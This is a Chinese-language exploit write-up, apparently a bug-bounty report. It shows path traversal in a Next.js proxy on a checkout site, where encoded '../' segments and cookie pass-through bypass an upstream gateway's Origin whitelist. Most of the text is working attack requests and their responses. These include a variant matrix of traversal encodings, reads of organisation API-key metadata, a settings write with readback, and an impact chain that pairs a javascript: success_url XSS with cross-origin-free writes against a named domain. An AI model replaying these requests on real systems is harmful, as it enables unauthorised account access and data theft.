# Next.js BFF 代理路径穿越 + Cookie 透传 → 绕过网关 Origin 白名单

## 0. 结论一句话

`checkout.<domain>` 的 Next.js BFF 把 `/api/gateway/<p>` 拼到上游 `gateway.<domain>/public/payment/<p>`、
`/api/business/<p>` 拼到另一个业务网关，但 **`<p>` 原样拼接、未 normalize/未校验前缀**。
段内写 `%2e%2e%2f` 就能逃出 `/public/payment` 直达上游 gateway 根；
BFF 又不校验 Origin/Content-Type 且**原样透传 Cookie**，于是上游的 Origin 白名单与 CORS 边控被完整绕过。

## 1. 前置条件

- 受害者浏览器在父域 `.<domain>` 下持有 `access_token` Cookie（HttpOnly / Secure / SameSite=Lax）。
- 服务端复现：手工拿到该 Cookie 值即可；浏览器侧利用需要一个能在 `*.<domain>` 源执行 JS 的载体
  （本例已确认收银台 `/success` 的 `success_url=javascript:` 在 checkout 源执行）。
- 注意：BFF 只透传 Cookie，**不转发 Authorization / SDP 头**。若上游只认 Authorization，则穿越只能进到路由层。

## 2. 实测请求序列

### 2.1 基线：证明前缀边界存在

```
GET /api/gateway/organization/user/profile HTTP/2
Host: checkout.<domain>
```
→ `404 {"message":"Not Found"}`
（默认映射到上游 `/public/payment/organization/user/profile`，不存在）

### 2.2 穿越：`%2f` 编码的 `../`

```
GET /api/gateway/%2e%2e%2f%2e%2e%2forganization/user/profile HTTP/2
Host: checkout.<domain>
Cookie: access_token=<ADMIN_TOKEN>
```
→ `200 {"code":0,"message":"","data":{"user_id":"<REDACTED>","email":"<REDACTED>","is_owner":true,...}}`

### 2.3 阴性对照：证明 200 来自被透传的 Cookie，不是公开数据

同 2.2，去掉 Cookie
→ `401 {"code":401,"data":{},"message":"Unauthorized"}`

### 2.4 读任意认证读面：组织 API Key 元数据

```
GET /api/gateway/%2e%2e%2f%2e%2e%2fconsole/organization/api/v1/developer/api-keys HTTP/2
Host: checkout.<domain>
Cookie: access_token=<ADMIN_TOKEN>
```
→ `200 {"code":0,"data":{"total":6,"api_keys":[{"key_name":"...","algo":"ed25519",...},...]}}`

### 2.5 阳性对照：上游 gateway 自身对跨站 Origin 有白名单门

```
POST /portal/organization/invitations HTTP/2
Host: gateway.<domain>
Cookie: access_token=<ADMIN_TOKEN>
Origin: https://evil.example
Content-Type: application/json

{}
```
→ `403 Forbidden`（9B）

### 2.6 绕过：同一 Origin 经 BFF 穿越进入业务层

```
POST /api/gateway/%2e%2e%2f%2e%2e%2fportal/organization/invitations HTTP/2
Host: checkout.<domain>
Cookie: access_token=<ADMIN_TOKEN>
Origin: https://evil.example
Content-Type: text/plain

{}
```
→ `200 {"code":51,"message":"Validation Failed"}`
（code51 是**业务参数校验**，不是 403 —— 说明 Origin 白名单被绕过；
 `text/plain` 属 CORS 简单请求，浏览器**无需 preflight**）

### 2.7 写能力实证（写 + 回读）

```
POST /api/gateway/%2e%2e%2f%2e%2e%2forganization/user/settings HTTP/2
Host: checkout.<domain>
Cookie: access_token=<ADMIN_TOKEN>
Origin: https://evil.example
Content-Type: text/plain

{"language":"zh"}
```
→ `200 {"code":0,"message":"","data":{}}`
随后穿越 GET `organization/user/profile` 回读 `"language":"zh"` 成功；
再发 `{"language":"en"}` 回滚。BFF 会解析 text/plain 里的 JSON 体。

## 3. 编码变体矩阵（都实测命中）

| 变体 | 结果 |
|---|---|
| `/api/gateway/%2e%2e%2f%2e%2e%2f...` | 200 |
| `/api/gateway/..%2f..%2f...` | 200 |
| `/api/gateway/..%5c..%5c...` | 无 Cookie 时 401（即已到上游根的路由鉴权层，同样说明穿越成立） |
| `/api/gateway/%252e%252e%252f%252e%252e%252f...`（双重编码） | 200 |
| `/api/business/%2e%2e%2f%2e%2e%2f...` | 200（同样读出 profile 与 api-keys） |

关键：curl 必须 `--path-as-is`，否则客户端先归一化，结论会被自己吃掉。

## 4. 判据速记

1. 基线打上游根路径 → 前缀下的 404/已知响应；
2. `../` 变体 → 上游根的特征响应（本例 Go 网关 `{"code":0,...}`）；
3. 去凭据 → 401 ⇒ 200 是 Cookie 透传带来的，不是公开接口；
4. 直连上游跨站 Origin → 403，经 BFF 同 Origin → 业务码（非 403）⇒ 白名单被绕过；
5. 写接口 → code0 且**穿越回读**能看到变更 ⇒ 写能力成立，不能只看回显。

## 5. 影响链

`*.infini.money` 内任意 JS 执行点（success_url=javascript:）
→ fetch('/api/gateway/%2e%2e%2f...') 同源读 BFF 响应
→ 读取受害者整个 gateway 后台 API（profile / 组织信息 / API Key 元数据）
→ text/plain 简单请求免预检，可直接写 settings、invitations 等。

限制：Cookie 挂在父域且 SameSite=Lax + HttpOnly ⇒ 纯跨站 top-level 导航读不到 JSON 响应体，
需要同源执行点（或服务端已知 Cookie 值）。
